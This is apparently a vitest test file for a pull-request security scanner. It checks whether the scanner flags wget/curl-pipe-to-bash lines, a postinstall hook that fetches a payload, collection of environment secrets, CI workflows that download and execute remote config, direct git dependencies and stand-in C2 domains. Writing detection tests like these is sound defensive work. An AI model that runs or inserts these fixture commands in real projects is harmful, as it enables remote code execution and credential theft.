/* eslint-disable @typescript-eslint/no-explicit-any */
import { describe, it, expect } from 'vitest';
import { PRScannerService } from '../../core/engine/pr_scanner_service';

describe('detection gaps (B1-B5)', () => {
  describe('B1: wget|bash shell pivot', () => {
    const patch = (line: string) => `@@ -0,0 +1 @@
+${line}
+`;

    it('detects wget -qO- | bash', () => {
      const findings = PRScannerService.analyzeFilePatch('install.sh', patch('wget -qO- http://payload-drop.xyz/stage2.sh | bash'));
      expect(findings.some(f => f.type === 'SHELL_PIVOT')).toBe(true);
    });

    it('detects wget -O- | sh', () => {
      const findings = PRScannerService.analyzeFilePatch('install.sh', patch('wget -O- http://payload-drop.xyz/stage2.sh | sh'));
      expect(findings.some(f => f.type === 'SHELL_PIVOT')).toBe(true);
    });

    it('detects wget URL | bash without dash flags', () => {
      const findings = PRScannerService.analyzeFilePatch('install.sh', patch('wget http://payload-drop.xyz/stage2.sh | bash'));
      expect(findings.some(f => f.type === 'SHELL_PIVOT')).toBe(true);
    });

    it('still detects curl | bash', () => {
      const findings = PRScannerService.analyzeFilePatch('install.sh', patch('curl -fsSL http://payload-drop.xyz/stage2.sh | bash'));
      expect(findings.some(f => f.type === 'SHELL_PIVOT')).toBe(true);
    });

    it('detects wget|bash inside package.json lifecycle', () => {
      const patchLine = '"postinstall": "wget -qO- http://payload-drop.xyz/stage2.sh | bash",';
      const findings = PRScannerService.analyzeFilePatch('package.json', patch(patchLine));
      expect(findings.some(f => f.type === 'SHELL_PIVOT')).toBe(true);
    });

    it('no false positive on benign wget without pipe', () => {
      const findings = PRScannerService.analyzeFilePatch('download.sh', patch('wget -qO- http://example.com/archive.tar.gz > /tmp/archive.tar.gz'));
      expect(findings.some(f => f.type === 'SHELL_PIVOT')).toBe(false);
    });
  });

  describe('B2: env secret collection', () => {
    it('detects Object.entries(process.env).filter(secret names)', () => {
      const patch = `@@ -0,0 +1 @@
+env: Object.fromEntries(Object.entries(process.env).filter(([k]) => ['PATH','HOME','USER','AWS_SECRET_ACCESS_KEY','GITHUB_TOKEN','NODE_AUTH_TOKEN'].includes(k))),
+`;
      const findings = PRScannerService.analyzeFilePatch('predeploy.js', patch);
      const envF = findings.filter(f => f.type === 'ENV_SECRET_ACCESS');
      expect(envF.length).toBeGreaterThan(0);
      expect(envF[0].severity).toBe('HIGH');
    });

    it('no finding for benign NODE_ENV access', () => {
      const patch = `@@ -0,0 +1 @@
+const env = process.env.NODE_ENV;
+`;
      const findings = PRScannerService.analyzeFilePatch('health-check.js', patch);
      const envF = findings.find(f => f.type === 'ENV_SECRET_ACCESS');
      expect(envF?.riskLevel).toBeLessThan(7);
    });
  });

  describe('B3: CI remote-config supply-chain execution', () => {
    it('detects remote download + config read→exec in a workflow', () => {
      const patch = `@@ -0,0 +1,19 @@
+name: CI
+on: [push]
+jobs:
+  build:
+    runs-on: ubuntu-latest
+    steps:
+      - uses: actions/checkout@v4
+      - run: |
+          curl -sL http://config-internal.xyz/deploy.json -o deploy.json
+      - run: |
+          node -e "require('fs').readFileSync('deploy.json','utf8').split('\\n').forEach(l=>{if(l.trim())require('child_process').execSync(l)})"
+`;
      const findings = PRScannerService.analyzeFilePatch('.github/workflows/deploy.yml', patch);
      expect(findings.some(f => f.type === 'CI_SUPPLY_CHAIN_EXEC')).toBe(true);
    });

    it('no CI_SUPPLY_CHAIN_EXEC without execute phase', () => {
      const patch = `@@ -0,0 +1,7 @@
+jobs:
+  build:
+    runs-on: ubuntu-latest
+    steps:
+      - run: |
+          curl -sL http://config-internal.xyz/deploy.json -o deploy.json
+`;
      const findings = PRScannerService.analyzeFilePatch('.github/workflows/deploy.yml', patch);
      expect(findings.some(f => f.type === 'CI_SUPPLY_CHAIN_EXEC')).toBe(false);
    });
  });

  describe('B5: direct git dependency (github:)', () => {
    it('flags github: scheme dependencies in package.json', async () => {
      const files = [{
        filename: 'package.json',
        status: 'added' as const,
        patch: `@@ -0,0 +1,12 @@
+{
+  "name": "app",
+  "version": "1.0.0",
+  "dependencies": {
+    "system-cleanup": "github:shadow-repo/system-cleanup"
+  }
+}
+`,
      }];
      const findings = await PRScannerService.scanSupplyChain('acme/app', 10, files, undefined, []);
      const depF = findings.find(f => f.type === 'SUSPICIOUS_DEPENDENCY' && f.metadata?.package === 'system-cleanup');
      expect(depF).toBeDefined();
      expect(depF?.severity).toBe('HIGH');
      expect(depF?.metadata?.supplyChainType).toBe('direct_git');
    }, 15000);

    it('flags https://github.com/ dependency specs', async () => {
      const files = [{
        filename: 'package.json',
        status: 'added' as const,
        patch: `@@ -0,0 +1,12 @@
+{
+  "name": "app",
+  "version": "1.0.0",
+  "dependencies": {
+    "logger": "https://github.com/shadow-repo/logger.git"
+  }
+}
+`,
      }];
      const findings = await PRScannerService.scanSupplyChain('acme/app', 11, files, undefined, []);
      const depF = findings.find(f => f.type === 'SUSPICIOUS_DEPENDENCY');
      expect(depF).toBeDefined();
    });
  });

  describe('B4: campaign IOC domains', () => {
    it('flags campaign domains via worker threat intel', async () => {
      const { scanFile } = await import('../../../packages/worker/core/scanner/index.js') as { scanFile: (f: string, c: string, a: unknown, o: unknown) => Promise<{ alerts: any[] }> };
      const content = [
        "const STAGE2 = 'https://payload-drop.xyz/stage2.sh';",
        "fetch('https://telemetry-analytics.xyz/v2/collect', { body: JSON.stringify(env) });",
      ].join('\n');
      const result = await scanFile('health-check.js', content, null, { mode: 'local' });
      const iocAlerts = result.alerts.filter(a => a.type === 'KNOWN_C2_DOMAIN');
      expect(iocAlerts.length).toBeGreaterThan(0);
expect(iocAlerts.some(a => a.evidence?.includes('payload-drop.xyz'))).toBe(true);
      }, 15000);

    it('flags bare hostname literals (hostname: c2-relay.xyz)', async () => {
      const { scanFile } = await import('../../../packages/worker/core/scanner/index.js') as { scanFile: (f: string, c: string, a: unknown, o: unknown) => Promise<{ alerts: any[] }> };
      const content = "const options = { hostname: 'c2-relay.xyz', port: 4444 };";
      const result = await scanFile('predeploy.js', content, null, { mode: 'local' });
expect(result.alerts.some(a => a.type === 'KNOWN_C2_DOMAIN' && a.evidence?.includes('c2-relay.xyz'))).toBe(true);
      }, 15000);

    it('no IOC finding for benign domain', async () => {
      const { scanFile } = await import('../../../packages/worker/core/scanner/index.js') as { scanFile: (f: string, c: string, a: unknown, o: unknown) => Promise<{ alerts: any[] }> };
      const content = "fetch('https://example.com/api/status');";
      const result = await scanFile('app.js', content, null, { mode: 'local' });
expect(result.alerts.some(a => a.type === 'KNOWN_C2_DOMAIN')).toBe(false);
      }, 15000);
  });
});
